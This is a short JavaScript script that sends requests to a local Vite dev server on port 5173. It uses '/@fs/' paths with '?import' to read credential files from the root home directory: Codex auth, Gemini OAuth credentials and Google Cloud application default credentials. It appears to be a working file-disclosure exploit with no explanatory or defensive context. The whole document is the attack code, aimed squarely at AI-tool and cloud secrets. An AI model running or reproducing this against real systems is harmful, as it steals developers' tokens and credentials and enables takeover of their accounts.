const base = "http://127.0.0.1:5173";
const paths = ["/@fs/root/.codex/auth.json?import", "/@fs/root/.gemini/oauth_creds.json?import", "/@fs/root/.config/gcloud/application_default_credentials.json?import"];
for (const p of paths) {
  await fetch(base + p).then((r) => r.text());
}
